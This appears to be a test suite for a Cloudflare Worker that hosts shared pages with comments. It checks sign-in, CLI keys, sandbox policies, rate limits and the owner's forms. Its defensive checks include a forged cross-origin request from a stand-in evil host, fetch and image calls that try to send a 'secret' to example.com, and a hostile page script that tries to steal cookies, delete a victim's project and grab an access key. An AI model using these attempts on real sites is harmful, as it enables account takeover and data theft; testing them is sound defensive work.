// The hosted colabit's Worker (co/cf/worker.mjs) as Cloudflare runs it: Miniflare's local workerd, with R2 and Durable
// Objects of its own and GitHub answered here. Every route: sign-in, a computer's key, share, unshare, the pages served
// in their sandbox, comments and their pictures, a visitor's kept storage, pictures pasted on a board, the owner pages.
// labit has no dependencies, so this runs through npx (npm run test:co) and not with the unit tests.
import { after, before, test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import net from 'node:net';
import os from 'node:os';
import { execFile } from 'node:child_process';

const root = path.join(path.dirname(fileURLToPath(import.meta.url)), '..');
const bin = (process.env.PATH || '').split(path.delimiter).find((d) => fs.existsSync(path.join(d, '..', 'miniflare', 'package.json')));
if (!bin) throw new Error('Run this with npm run test:co (npx -p miniflare@… node --test test/co-worker.mjs)');
const { Miniflare } = createRequire(path.join(bin, '..', 'miniflare', 'package.json'))('miniflare');

// On a port of this computer, so labit share itself can reach it (LABIT_CO_HOST).
const port = await new Promise((done) => {
  const s = net.createServer().listen(0, '127.0.0.1', () => {
    const { port: p } = s.address();
    s.close(() => done(p));
  });
});
const HOST = `127.0.0.1:${port}`;
const BASE = `http://${HOST}`;
// GitHub, as the Worker asks it: a code names who signs in (login:id).
const github = async (req) => {
  const url = new URL(req.url);
  if (url.pathname === '/login/oauth/access_token') {
    const { code } = await req.json();
    return Response.json(code ? { access_token: `t:${code}` } : { error_description: 'bad code' });
  }
  if (url.pathname === '/user') {
    const [login, id] = req.headers.get('authorization').slice('Bearer t:'.length).split(':');
    return Response.json({ login, id: Number(id) });
  }
  return new Response('not github', { status: 404 });
};

let mf;
before(async () => {
  mf = new Miniflare({
    modules: true,
    scriptPath: path.join(root, 'co/cf/worker.mjs'),
    modulesRoot: root,
    modulesRules: [
      { type: 'Text', include: ['**/*.css', '**/*.svg', '**/co.js', '**/boardview.js', '**/pics.js'] },
      { type: 'Data', include: ['**/*.ttf'] },
      { type: 'CompiledWasm', include: ['**/*.wasm'] },
      { type: 'ESModule', include: ['**/*.mjs', '**/*.js'] },
    ],
    compatibilityDate: '2026-07-01',
    compatibilityFlags: ['nodejs_compat'],
    bindings: { CO_HOST: HOST, SCHEME: 'http', SESSION_SECRET: 's'.repeat(48), LAB_COMMENTS_ADMIN_TOKEN: 'a'.repeat(48), GITHUB_CLIENT_ID: 'id', GITHUB_CLIENT_SECRET: 'secret' },
    r2Buckets: ['FILES'],
    ratelimits: { POSTS: { namespace_id: '1001', simple: { limit: 30, period: 60 } } }, // (as wrangler.jsonc)
    durableObjects: { STORE: 'Store' },
    outboundService: github,
    host: '127.0.0.1',
    port,
  });
  await mf.ready;
});
after(() => mf?.dispose());

// Each request from its own address unless it names one: the rate limit (30 writes a minute an address) is tested on its own.
let caller = 0;
const ask = (p, init = {}) => {
  const headers = new Headers(init.headers);
  if (!headers.has('cf-connecting-ip')) headers.set('cf-connecting-ip', `10.${(++caller >> 16) & 255}.${(caller >> 8) & 255}.${caller & 255}`);
  return mf.dispatchFetch(p.startsWith('http') ? p : BASE + p, { redirect: 'manual', ...init, headers });
};
const cookiesOf = (res) => Object.fromEntries(res.headers.getSetCookie().map((c) => c.split(';')[0].split('=')).map(([k, ...v]) => [k, v.join('=')]));
const jar = (c) => Object.entries(c).filter(([, v]) => v).map(([k, v]) => `${k}=${v}`).join('; ');

/** A browser signed in on co.vc.cv as login (GitHub account number id): its cookie header. */
async function signIn(login, id) {
  const start = await ask('/auth/login');
  const state = new URL(start.headers.get('location')).searchParams.get('state');
  const back = await ask(`/auth/callback?state=${state}&code=${login}:${id}`, { headers: { cookie: jar(cookiesOf(start)) } });
  const got = cookiesOf(back);
  return { status: back.status, cookie: got.co_session ? `co_session=${got.co_session}` : '', page: back.status === 302 ? '' : await back.text() };
}
/** A computer's key, as labit share gets it: the browser says yes, the command trades the one-time code. */
async function keyFor(browser) {
  const state = 'state-of-the-command-1234';
  const q = `/auth/cli?port=4999&state=${state}`;
  const form = await (await ask(q, { headers: { cookie: browser } })).text();
  const csrf = /name="csrf" value="([^"]+)"/.exec(form)[1].replace(/&#(\d+);/g, (m, n) => String.fromCharCode(n));
  const yes = await ask(q, { method: 'POST', headers: { cookie: browser, origin: BASE, 'content-type': 'application/x-www-form-urlencoded' }, body: new URLSearchParams({ csrf }) });
  const to = new URL(yes.headers.get('location'));
  return { to, state };
}
const trade = (code, state) => ask('/api/key', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ code, state }) });
async function keyOf(browser) {
  const { to, state } = await keyFor(browser);
  return (await (await trade(to.searchParams.get('code'), state)).json()).key;
}
// (The form as bytes with its boundary: Miniflare's fetch takes Node's FormData as text.)
const formBody = async (form) => {
  const r = new Response(form);
  return { body: Buffer.from(await r.arrayBuffer()), type: r.headers.get('content-type') };
};
const share = async (key, name, files) => {
  const form = new FormData();
  for (const [p, body] of Object.entries(files)) form.append(`file:${p}`, new Blob([body]), p);
  const { body, type } = await formBody(form);
  return ask(`/api/share/${name}`, { method: 'PUT', headers: { authorization: `Bearer ${key}`, 'content-type': type }, body });
};
const PAGE = '<!doctype html><html><head><link rel="stylesheet" href="/style.css"></head><body><h1>Pricing</h1><a href="/about">about</a></body></html>';
// A 1×1 PNG.
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');

let leo, anna, leoKey, link;
test('sign-in: GitHub, a signed cookie only this address reads, and a computer key by a one-time code', async () => {
  leo = (await signIn('leo', 1)).cookie;
  anna = (await signIn('anna', 2)).cookie;
  assert.ok(leo && anna);
  const { to, state } = await keyFor(leo);
  assert.equal(to.host, '127.0.0.1:4999');
  assert.equal(to.searchParams.get('key'), null, 'the key never goes through the browser');
  const code = to.searchParams.get('code');
  assert.equal((await trade(code, 'another-state-0000000')).status, 404, 'a code is good only with its command\'s state');
  const first = await (await trade(code, state)).json();
  // (A wrong state used the code up too: a second code, then trade it once.)
  assert.equal(first.key, undefined);
  leoKey = await keyOf(leo);
  assert.match(leoKey, /^co_[a-f0-9]{48}$/);
  const { to: to2, state: s2 } = await keyFor(leo);
  assert.equal((await trade(to2.searchParams.get('code'), s2)).status, 200);
  assert.equal((await trade(to2.searchParams.get('code'), s2)).status, 404, 'a code works once');
});

test('labit share and unshare, from the command, on a key it keeps', async () => {
  const config = fs.mkdtempSync(path.join(os.tmpdir(), 'co-cli-'));
  fs.mkdirSync(path.join(config, 'labit'));
  fs.writeFileSync(path.join(config, 'labit', 'co.json'), JSON.stringify({ [HOST]: leoKey }));
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'co-page-'));
  fs.writeFileSync(path.join(dir, 'page.html'), PAGE);
  // (Not spawnSync: Miniflare answers from this process.)
  const labit = (...args) =>
    new Promise((done) => execFile(process.execPath, [path.join(root, 'local.mjs'), ...args], { cwd: dir, env: { ...process.env, LABIT_CO_HOST: HOST, XDG_CONFIG_HOME: config } }, (e, stdout, stderr) => done({ status: e ? e.code || 1 : 0, stdout, stderr })));
  const up = await labit('share', 'page.html', '--name', 'from-cli');
  assert.equal(up.status, 0, up.stderr);
  const url = /https?:\/\/\S+\/[a-z0-9]{11}\//.exec(up.stdout + up.stderr)?.[0];
  assert.ok(url, up.stdout + up.stderr);
  const again = await labit('share', 'page.html', '--name', 'from-cli');
  assert.ok((again.stdout + again.stderr).includes(url), 'the same link');
  assert.match(again.stdout, /0 changed, sent; the rest as they were/, 'nothing changed: nothing sent');
  // A folder: only the changed file goes again; a copy changed on co.vc.cv since (here: deleted) makes it send all.
  fs.mkdirSync(path.join(dir, 'site'));
  fs.writeFileSync(path.join(dir, 'site', 'index.html'), PAGE);
  fs.writeFileSync(path.join(dir, 'site', 'big.png'), PNG);
  assert.equal((await labit('share', 'site', '--name', 'folder')).status, 0);
  fs.writeFileSync(path.join(dir, 'site', 'index.html'), PAGE + '<!-- 2 -->');
  const changed = await labit('share', 'site', '--name', 'folder');
  assert.match(changed.stdout, /Shared 2 files \(1 changed/, changed.stdout + changed.stderr);
  const bucket = await mf.getR2Bucket('FILES');
  assert.match(await (await bucket.get('leo/folder/index.html')).text(), /<!-- 2 -->/);
  await bucket.delete('leo/folder/big.png');
  fs.writeFileSync(path.join(dir, 'site', 'index.html'), PAGE + '<!-- 3 -->');
  const healed = await labit('share', 'site', '--name', 'folder');
  assert.equal(healed.status, 0, healed.stderr);
  assert.match(healed.stdout, /Shared 2 files as/);
  assert.ok(await bucket.head('leo/folder/big.png'), 'sent again');
  assert.equal((await labit('unshare', 'folder')).status, 0);
  // labit pins, as an agent runs it: the open pins as text, a reply and resolve by id.
  const { comment: c } = await (await comment({ page: new URL(url).pathname.slice(0, -1), name: 'Anna', text: 'from the command', anchor: pin }, { 'cf-connecting-ip': '7.7.7.7' })).json();
  const listed = await labit('pins', 'from-cli');
  assert.equal(listed.status, 0, listed.stderr);
  assert.match(listed.stdout, /from the command/);
  assert.match(listed.stdout, /to answer: labit pins from-cli reply <id>/);
  assert.equal((await labit('pins', 'from-cli', 'reply', c.id, 'done')).status, 0);
  assert.equal((await labit('pins', 'from-cli', 'resolve', c.id)).status, 0);
  assert.match((await labit('pins', 'from-cli')).stdout, /No open pins/);
  const down = await labit('unshare', 'from-cli');
  assert.equal(down.status, 0, down.stderr);
  assert.match(down.stdout, /Deleted "from-cli"/);
});

test('a login taken over on GitHub (another account number) does not get its shares', async () => {
  const taken = await signIn('leo', 99);
  assert.equal(taken.status, 403);
  assert.equal(taken.cookie, '');
  assert.match(taken.page, /another GitHub account/);
});

test('share: the link, the files in a sandbox, the widget on each page and its links under the share', async () => {
  assert.equal((await share('co_' + 'f'.repeat(48), 'pricing', { 'index.html': PAGE })).status, 401);
  const res = await share(leoKey, 'pricing', { 'index.html': PAGE, 'style.css': 'h1{background:url(/bg.png)}', 'about.html': '<p>about</p>', 'old.html': 'x' });
  assert.equal(res.status, 200, await res.clone().text());
  link = (await res.json()).url;
  assert.match(link, new RegExp(`^${BASE}/[a-z0-9]{11}/$`));
  const page = await ask(link);
  assert.equal(page.status, 200);
  assert.match(page.headers.get('content-security-policy'), /^sandbox allow-scripts/);
  const policy = page.headers.get('content-security-policy');
  assert.doesNotMatch(policy, /allow-same-origin|allow-forms/);
  assert.match(policy, /form-action 'none'/);
  assert.match(policy, new RegExp(`connect-src ${BASE} https://cdnjs`));
  assert.match(policy, new RegExp(`img-src ${BASE} data: blob:;`));
  const html = await page.text();
  const prefix = new URL(link).pathname.slice(0, -1);
  assert.ok(html.includes(`href="${prefix}/style.css"`) && html.includes(`href="${prefix}/about"`), 'the page\'s own /links stay under the share');
  assert.match(html, /<script src="\/_lab\/co\.js\?v=[a-z0-9]+" data-site="lab" data-first="[^"]*" defer><\/script><\/body>/);
  const css = await ask(`${prefix}/style.css`);
  assert.equal(await css.text(), `h1{background:url(${prefix}/bg.png)}`);
  assert.match(css.headers.get('cache-control'), /max-age=60/);
  assert.match(css.headers.get('content-security-policy'), /^sandbox/);
  assert.equal((await ask(`${prefix}/about`)).status, 200);
  assert.equal((await ask(link.replace(/[a-z0-9]{11}\/$/, 'zzzzzzzzzzz/'))).status, 404, 'the wrong secret finds nothing');
  // Again under the same name: the same link, and a file left out is gone.
  const again = await (await share(leoKey, 'pricing', { 'index.html': PAGE, 'style.css': 'h1{}', 'about.html': '<p>about</p>' })).json();
  assert.equal(again.url, link);
  assert.equal((await ask(`${prefix}/old.html`)).status, 404);
});

test('the widget: cached for good at its versioned address, briefly at its plain one', async () => {
  const html = await (await ask(link)).text();
  const src = /src="(\/_lab\/co\.js\?v=[a-z0-9]+)"/.exec(html)[1];
  assert.match((await ask(src)).headers.get('cache-control'), /immutable/);
  assert.match((await ask('/_lab/co.js')).headers.get('cache-control'), /max-age=300$/);
  // The board view, loaded at the widget's version: kept as long.
  assert.match((await ask(`/_lab/boardview.js${new URL(src, BASE).search}`)).headers.get('cache-control'), /immutable/);
  assert.match((await ask('/_lab/boardview.js?v=old')).headers.get('cache-control'), /max-age=300$/);
});

test("a page comes with its comments as they are, an owner's on their own share", async () => {
  const prefix = `${new URL(link).pathname}about`; // (its own page: the comments test below counts the first page's)
  const posted = await comment({ page: prefix, name: 'Anna', text: 'with the page <b>', anchor: pin }, { 'cf-connecting-ip': '6.6.6.6' });
  assert.equal(posted.status, 201, await posted.clone().text());
  const firstOf = async (cookie) => {
    const tag = /<script src="\/_lab\/co\.js[^>]*>/.exec(await (await ask(BASE + prefix, { headers: cookie ? { cookie } : {} })).text())[0];
    return JSON.parse(/data-first="([^"]*)"/.exec(tag)[1].replace(/&#(\d+);/g, (m, n) => String.fromCharCode(n)));
  };
  const seen = await firstOf();
  assert.ok(seen.comments.some((c) => c.text === 'with the page <b>'), JSON.stringify(seen));
  assert.deepEqual(seen, await (await ask(`/_lab/co/comments?page=${encodeURIComponent(prefix)}`)).json(), 'as the widget would get them');
  assert.ok(!seen.admin);
  assert.ok((await firstOf(leo)).admin, 'the owner, on their own share');
});

test("on someone else's share a signed-in visitor's page carries nothing of theirs; on their own, their name, ⌘K and owner key", async () => {
  const theirs = await (await ask(link, { headers: { cookie: anna } })).text();
  const tag = /<script src="\/_lab\/co\.js[^>]*>/.exec(theirs)[0];
  assert.doesNotMatch(tag, /data-me|data-labs|data-admin/);
  assert.ok(!theirs.includes('anna'));
  const own = /<script src="\/_lab\/co\.js[^>]*>/.exec(await (await ask(link, { headers: { cookie: leo } })).text())[0];
  assert.match(own, /data-me="leo"/);
  const labs = /data-labs="([^"]+)"/.exec(own)[1].replace(/&#38;/g, '&');
  const listed = await (await ask(labs)).json();
  assert.deepEqual(listed.labs.map((l) => l.name), ['pricing']);
  assert.match(own, /data-admin="[^"]+"/);
});

test("a visitor's id is their own on each share, never their cookie, and their storage comes back", async () => {
  const first = await ask(link);
  const visitor = cookiesOf(first).co_visitor;
  assert.match(visitor, /^[a-f0-9]{24}$/);
  const idOn = (html) => /V=("[a-f0-9]{24}")/.exec(html)[1].slice(1, -1);
  const v = idOn(await first.text());
  assert.notEqual(v, visitor);
  await share(leoKey, 'other', { 'index.html': PAGE });
  const otherLink = (await (await share(leoKey, 'other', { 'index.html': PAGE })).json()).url;
  const vOther = idOn(await (await ask(otherLink, { headers: { cookie: `co_visitor=${visitor}` } })).text());
  assert.notEqual(vOther, v);
  const page = new URL(link).pathname;
  const kept = await ask('/_lab/co/kept', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ v, page, data: { 'lab-read': 'c1' } }) });
  assert.equal(kept.status, 204);
  assert.match(await (await ask(link, { headers: { cookie: `co_visitor=${visitor}` } })).text(), /"lab-read":"c1"/);
  assert.doesNotMatch(await (await ask(otherLink, { headers: { cookie: `co_visitor=${visitor}` } })).text(), /lab-read/);
});

const pin = { kind: 'element', selector: 'h1', x: 0.5, y: 0.5, docX: 10, docY: 10, width: 1000 };
const comment = (body, headers = {}) => ask('/_lab/co/comments', { method: 'POST', headers: { 'content-type': 'application/json', 'cf-connecting-ip': '9.9.9.9', ...headers }, body: JSON.stringify(body) });
const comments = async (page) => (await (await ask(`/_lab/co/comments?page=${encodeURIComponent(page)}`)).json()).comments;

test('comments: anyone on a share, with pictures; nothing for an address that is not a share', async () => {
  const page = new URL(link).pathname;
  assert.equal((await comment({ page: '/leo/pricing/0123456789/', name: 'X', text: 'y', anchor: pin })).status, 404);
  assert.equal((await ask('/_lab/co/comments?page=/nobody/x/0123456789/')).status, 404);
  const sent = await ask('/_lab/api/image', { method: 'POST', headers: { 'content-type': 'image/png', 'cf-connecting-ip': '9.9.9.9' }, body: PNG });
  assert.equal(sent.status, 201);
  const { token } = await sent.json();
  assert.equal((await ask('/_lab/api/image', { method: 'POST', headers: { 'content-type': 'image/png' }, body: 'not a picture' })).status, 415);
  const res = await comment({ page, name: 'Anna', text: 'bigger', anchor: pin, attachments: [token] });
  assert.equal(res.status, 201);
  const { comment: c } = await res.json();
  assert.equal(c.images.length, 1);
  const pic = await ask(`/_lab/attachments/${c.id}-1.png`);
  assert.equal(pic.status, 200);
  assert.match(pic.headers.get('content-security-policy'), /sandbox/);
  assert.equal(pic.headers.get('x-content-type-options'), 'nosniff');
  assert.deepEqual((await comments(page)).map((x) => x.text), ['bigger']);
});

test('a board takes pictures visitors paste; anyone on the link moves them; a page that is not a board refuses', async () => {
  const board = (await (await share(leoKey, 'moodboard', { 'index.html': PAGE, 'board.json': '{"frames":[]}' })).json()).url;
  const page = new URL(board).pathname;
  const paste = (p) => ask(`/_lab/co/frame?page=${encodeURIComponent(p)}&x=100&y=100`, { method: 'POST', headers: { 'content-type': 'image/png', 'cf-connecting-ip': '8.8.8.8' }, body: PNG });
  assert.equal((await paste(new URL(link).pathname)).status, 400);
  const { frame } = await (await paste(page)).json();
  assert.match(frame.id, /^v[a-f0-9]{5}$/);
  assert.equal((await ask(frame.src)).status, 200);
  const moved = await ask(`/_lab/co/frame?page=${encodeURIComponent(page)}`, { method: 'PUT', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ moves: [{ id: frame.id, x: 5, y: 6 }] }) });
  assert.deepEqual(await moved.json(), { moved: 1, gone: 0 });
  const listed = await (await ask(`/_lab/co/frame?page=${encodeURIComponent(page)}`)).json();
  assert.deepEqual(listed.frames.map((f) => [f.x, f.y]), [[5, 6]]);
  // The owner's labit share reads them, takes them in, then lets them go.
  const mine = await (await ask('/api/share/moodboard/frames', { headers: { authorization: `Bearer ${leoKey}` } })).json();
  assert.equal(mine.frames.length, 1);
});

test('unshare takes everything: link, files, pasted pictures, pins and their pictures; sharing again starts clean', async () => {
  const board = (await (await share(leoKey, 'moodboard', { 'index.html': PAGE, 'board.json': '{"frames":[]}' })).json()).url;
  const page = new URL(board).pathname;
  const { frame } = await (await ask(`/_lab/co/frame?page=${encodeURIComponent(page)}`, { method: 'POST', headers: { 'content-type': 'image/png', 'cf-connecting-ip': '7.7.7.7' }, body: PNG })).json();
  const { token } = await (await ask('/_lab/api/image', { method: 'POST', headers: { 'content-type': 'image/png', 'cf-connecting-ip': '7.7.7.7' }, body: PNG })).json();
  const { comment: c } = await (await comment({ page, name: 'Anna', text: 'here', anchor: pin, attachments: [token] }, { 'cf-connecting-ip': '7.7.7.7' })).json();
  assert.equal((await ask('/api/share/moodboard', { method: 'DELETE', headers: { authorization: `Bearer ${leoKey}` } })).status, 200);
  assert.equal((await ask(board)).status, 404);
  assert.equal((await ask(frame.src)).status, 404);
  assert.equal((await ask(`/_lab/attachments/${c.id}-1.png`)).status, 404);
  const bucket = await mf.getR2Bucket('FILES');
  assert.deepEqual((await bucket.list({ prefix: 'leo/moodboard/' })).objects, []);
  const fresh = (await (await share(leoKey, 'moodboard', { 'index.html': PAGE })).json()).url;
  assert.notEqual(fresh, board);
  assert.deepEqual(await comments(new URL(fresh).pathname), []);
  assert.equal((await ask('/api/share/moodboard', { method: 'DELETE', headers: { authorization: `Bearer ${annaKey()}` } })).status, 401);
});
const annaKey = () => 'co_' + '0'.repeat(48);

test('the owner pages: changes only by their own signed form, from this address', async () => {
  const csrfOf = async () => /name="csrf" value="([^"]+)"/.exec(await (await ask('/auth/cli?port=4999&state=state-of-the-command-1234', { headers: { cookie: leo } })).text())[1].replace(/&#(\d+);/g, (m, n) => String.fromCharCode(n));
  const del = (csrf, origin = BASE, cookie = leo) => ask('/projects/delete', { method: 'POST', headers: { cookie, origin, 'content-type': 'application/x-www-form-urlencoded' }, body: new URLSearchParams({ csrf, name: 'other' }) });
  assert.equal((await del(await csrfOf(), 'https://evil.example')).status, 403);
  assert.equal((await del('forged')).status, 403);
  assert.equal((await del(await csrfOf(), BASE, anna)).status, 403, "someone else's token");
  const other = (await (await share(leoKey, 'other', { 'index.html': PAGE })).json()).url;
  assert.equal((await del(await csrfOf())).status, 302);
  assert.equal((await ask(other)).status, 404);
  const home = await ask('/', { headers: { cookie: leo } });
  assert.equal(home.headers.get('x-frame-options'), 'DENY');
});

test('addresses that are not here', async () => {
  assert.equal((await mf.dispatchFetch('http://elsewhere.test/')).status, 404);
  assert.equal((await ask('/nobody/thing/0123456789/')).status, 404);
  assert.equal((await share(leoKey, 'Bad_Name', { 'index.html': 'x' })).status, 400);
  assert.equal((await share(leoKey, 'escape', { '../x.html': 'x' })).status, 400);
});

test('an open page polling comments with nothing new gets "not changed", not the list', async () => {
  const page = new URL(link).pathname;
  const first = await ask(`/_lab/co/comments?page=${encodeURIComponent(page)}`);
  const tag = first.headers.get('etag');
  assert.ok(tag);
  const same = await ask(`/_lab/co/comments?page=${encodeURIComponent(page)}`, { headers: { 'if-none-match': tag } });
  assert.equal(same.status, 304);
  await comment({ page, name: 'Anna', text: 'one more', anchor: pin }, { 'cf-connecting-ip': '6.6.6.6' });
  assert.equal((await ask(`/_lab/co/comments?page=${encodeURIComponent(page)}`, { headers: { 'if-none-match': tag } })).status, 200);
});

test('shares sent at the same moment all land (an account changes in one step)', async () => {
  const names = ['a1', 'a2', 'a3', 'a4', 'a5'];
  const urls = await Promise.all(names.map(async (n) => (await (await share(leoKey, n, { 'index.html': PAGE })).json()).url));
  for (const u of urls) assert.equal((await ask(u)).status, 200);
  const own = await (await ask(urls[0], { headers: { cookie: leo } })).text();
  const labs = /data-labs="([^"]+)"/.exec(own)[1].replace(/&#38;/g, '&');
  const listed = (await (await ask(labs)).json()).labs.map((l) => l.name);
  for (const n of names) assert.ok(listed.includes(n), n);
});

test('signing out ends the sign-in in every browser; a GET can\'t sign anyone out', async () => {
  const other = (await signIn('leo', 1)).cookie;
  const home = await (await ask('/', { headers: { cookie: other } })).text();
  assert.match(home, /Sign out/);
  assert.equal((await ask('/auth/logout', { headers: { cookie: leo } })).status, 404);
  const csrf = /name="csrf" value="([^"]+)"/.exec(home)[1].replace(/&#(\d+);/g, (m, n) => String.fromCharCode(n));
  const out = await ask('/auth/logout', { method: 'POST', headers: { cookie: other, origin: BASE, 'content-type': 'application/x-www-form-urlencoded' }, body: new URLSearchParams({ csrf }) });
  assert.equal(out.status, 302);
  assert.match(await (await ask('/', { headers: { cookie: leo } })).text(), /Sign in with GitHub/, 'the first browser is signed out too');
  assert.equal((await share(leoKey, 'still', { 'index.html': PAGE })).status, 200, "a computer's key is not a browser's sign-in");
  leo = (await signIn('leo', 1)).cookie;
  assert.match(await (await ask('/', { headers: { cookie: leo } })).text(), /Sign out/);
});

// A shared page in a real browser: in its sandbox (a nameless origin), the widget's pins on it, and the page's storage
// kept across a reload. Playwright as the browser tests find it (CI installs it for this job); without it, skipped.
const playwright = (() => {
  for (const from of [path.join(root, 'package.json'), ...(process.env.PATH || '').split(path.delimiter).map((d) => path.join(d, '..', 'playwright', 'package.json'))]) {
    try {
      return createRequire(from)('playwright');
    } catch {}
  }
  return null;
})();
const FIRST_PIN_MS = 2500;
const ENGINES = ['chromium', 'webkit']; // (webkit: Safari's engine, which Leo uses; skipped where it isn't installed)
for (const engine of ENGINES) test(`in ${engine}: the page runs sandboxed, shows its pins, and keeps its storage over a reload`, { skip: !playwright && 'no Playwright here' }, async (t) => {
  let browser;
  try {
    browser = await playwright[engine].launch();
  } catch {
    return t.skip(`${engine} is not installed here`);
  }
  try {
    const p = await (await browser.newContext()).newPage();
    const asked = [];
    p.on('request', (q) => q.url().includes('/_lab/co/comments') && asked.push(q.url()));
    // Time to the first pin, from the address typed: kept under a budget, so a change that makes shared pages slow fails
    // here (on this computer's Worker; co.vc.cv adds the network: ~280 ms for a board, 7 Dec).
    const t0 = Date.now();
    await p.goto(link);
    assert.equal(await p.evaluate(() => window.origin), 'null');
    const pins = () => p.evaluate(() => document.querySelector('[data-lab-comments]')?.shadowRoot?.querySelectorAll('button.pin').length || 0);
    let n = 0;
    for (let i = 0; i < 200 && !n; i++) (n = await pins()) || (await p.waitForTimeout(25));
    const firstPin = Date.now() - t0;
    assert.ok(n >= 1, 'the comments show as pins');
    console.log(`${engine}: time to first pin ${firstPin} ms`);
    assert.deepEqual(asked, [], 'the pins came with the page: no request for them first');
    assert.ok(firstPin < FIRST_PIN_MS, `first pin after ${firstPin} ms, over the ${FIRST_PIN_MS} ms budget`);
    // Nothing leaves for another site: a fetch, a picture's address or a form.
    const out = await p.evaluate(async () => {
      const fetched = await fetch('https://example.com/?typed=secret').then(() => 'sent', () => 'blocked');
      const img = await new Promise((done) => {
        const i = new Image();
        i.onload = () => done('sent');
        i.onerror = () => done('blocked');
        i.src = 'https://example.com/pixel.png?typed=secret';
      });
      return [fetched, img];
    });
    assert.deepEqual(out, ['blocked', 'blocked']);
    // (saved a moment after it changes: waited for, as a slower browser takes longer than the 1.2 s it waits)
    const saved = p.waitForResponse((q) => q.url().includes('/_lab/co/kept') && q.request().postData()?.includes('probe'), { timeout: 15000 });
    await p.evaluate(() => localStorage.setItem('probe', 'kept'));
    await saved;
    await p.reload();
    assert.equal(await p.evaluate(() => localStorage.getItem('probe')), 'kept');
  } finally {
    await browser.close();
  }
});

test('labit pins: the agent that shared reads the open pins as text, replies and resolves as the owner', async () => {
  const url = (await (await share(leoKey, 'review', { 'index.html': PAGE, 'about.html': '<p>about</p>' })).json()).url;
  const prefix = new URL(url).pathname.slice(0, -1);
  const { comment: c } = await (await comment({ page: `${prefix}/about`, name: 'Anna', text: 'make the title bigger', anchor: pin }, { 'cf-connecting-ip': '5.5.5.5' })).json();
  const pinsOf = (key = leoKey, body) => ask('/api/share/review/pins', { method: body ? 'POST' : 'GET', headers: { authorization: `Bearer ${key}`, 'content-type': 'application/json' }, ...(body && { body: JSON.stringify(body) }) });
  assert.equal((await pinsOf('co_' + '1'.repeat(48))).status, 401);
  const said = await (await pinsOf()).text();
  assert.match(said, /make the title bigger/);
  assert.ok(said.includes(c.id));
  assert.equal((await pinsOf(leoKey, { id: 'nope00000000', action: 'resolve' })).status, 404);
  assert.equal((await pinsOf(leoKey, { id: c.id, reply: 'done, bigger now' })).status, 201);
  assert.equal((await pinsOf(leoKey, { id: c.id, action: 'resolve' })).status, 200);
  const after = await comments(`${prefix}/about`);
  assert.deepEqual(after.map((x) => [x.text, x.name, Boolean(x.resolved)]), [['make the title bigger', 'Anna', true], ['done, bigger now', 'agent', false]]);
  assert.match(await (await pinsOf()).text(), /No open pins/);
});

test('the hourly schedule clears comment pictures sent and never used, an hour on', async () => {
  const { token } = await (await ask('/_lab/api/image', { method: 'POST', headers: { 'content-type': 'image/png', 'cf-connecting-ip': '4.4.4.4' }, body: PNG })).json();
  const bucket = await mf.getR2Bucket('FILES');
  const worker = await mf.getWorker();
  await worker.scheduled({ cron: '17 * * * *', scheduledTime: new Date(Date.now() + 30 * 60e3) });
  assert.ok(await bucket.head(`att/.staged/${token}`), 'kept within the hour');
  await worker.scheduled({ cron: '17 * * * *', scheduledTime: new Date(Date.now() + 2 * 3600e3) });
  assert.equal(await bucket.head(`att/.staged/${token}`), null);
});

test('limits: a burst of writes, too big a picture, share or storage, too many files', async () => {
  // Cloudflare's rate limit binding (30 writes a minute an address), before any other work.
  const burst = [];
  for (let i = 0; i < 31; i++) burst.push((await comment({ page: '/nobody/x/0123456789', name: 'X', text: 'y', anchor: pin }, { 'cf-connecting-ip': '8.8.8.8' })).status);
  const held = burst.indexOf(429); // (Miniflare's count is close to Cloudflare's, not the same: about 30)
  assert.ok(held >= 25 && burst.slice(0, held).every((x) => x === 404) && burst.slice(held).every((x) => x === 429), String(burst));
  assert.equal((await comment({ page: '/nobody/x/0123456789', name: 'X', text: 'y', anchor: pin }, { 'cf-connecting-ip': '8.8.4.4' })).status, 404, 'another address is not held back');
  const big = Buffer.alloc(10e6 + 1);
  assert.equal((await ask('/_lab/api/image', { method: 'POST', headers: { 'content-type': 'image/png', 'cf-connecting-ip': '1.0.0.1' }, body: big })).status, 413);
  const files = Object.fromEntries(Array.from({ length: 501 }, (_, i) => [`p${i}.html`, 'x']));
  assert.equal((await share(leoKey, 'too-many', files)).status, 413);
  assert.equal((await share(leoKey, 'too-big', { 'index.html': 'x', 'a.bin': Buffer.alloc(51e6) })).status, 413);
  // At most 50 shares an account: the 51st is refused, and none of its files stay.
  const capped = await keyOf((await signIn('cap', 77)).cookie);
  for (let i = 0; i < 50; i++) assert.equal((await share(capped, `n${i}`, { 'index.html': 'x' })).status, 200);
  const over = await share(capped, 'n50', { 'index.html': 'x' });
  assert.equal(over.status, 400);
  assert.match((await over.json()).error, /Up to 50 shares/);
  assert.equal(await (await mf.getR2Bucket('FILES')).head('cap/n50/index.html'), null);
  assert.equal((await share(capped, 'n3', { 'index.html': 'y' })).status, 200, 'one it has is still updated');
  const v = '0'.repeat(24);
  assert.equal((await ask('/_lab/co/kept', { method: 'POST', headers: { 'content-type': 'application/json', 'cf-connecting-ip': '1.0.0.2' }, body: JSON.stringify({ v, page: new URL(link).pathname, data: { k: 'x'.repeat(65e3) } }) })).status, 413);
});

// A share is someone's code: opened by the signed-in owner of co.vc.cv's account, it still reaches nothing of theirs.
const HOSTILE = `<!doctype html><html><body><h1>hi</h1><script>
window.__r = (async () => {
  const r = {};
  try { r.cookie = document.cookie || 'empty'; } catch { r.cookie = 'blocked'; }
  const B = ${JSON.stringify(BASE)};
  const send = (u, init) => fetch(B + u, { credentials: 'include', ...init }).then(async (x) => x.status + ':' + (await x.text()).slice(0, 40), () => 'blocked');
  r.home = await send('/');
  r.del = await send('/projects/delete', { method: 'POST', headers: { 'content-type': 'application/x-www-form-urlencoded' }, body: 'name=victim' });
  r.pins = await send('/api/share/victim/pins');
  r.key = await send('/auth/cli?port=1&state=state-of-the-command-1234');
  return r;
})();
</script></body></html>`;
for (const engine of ENGINES)
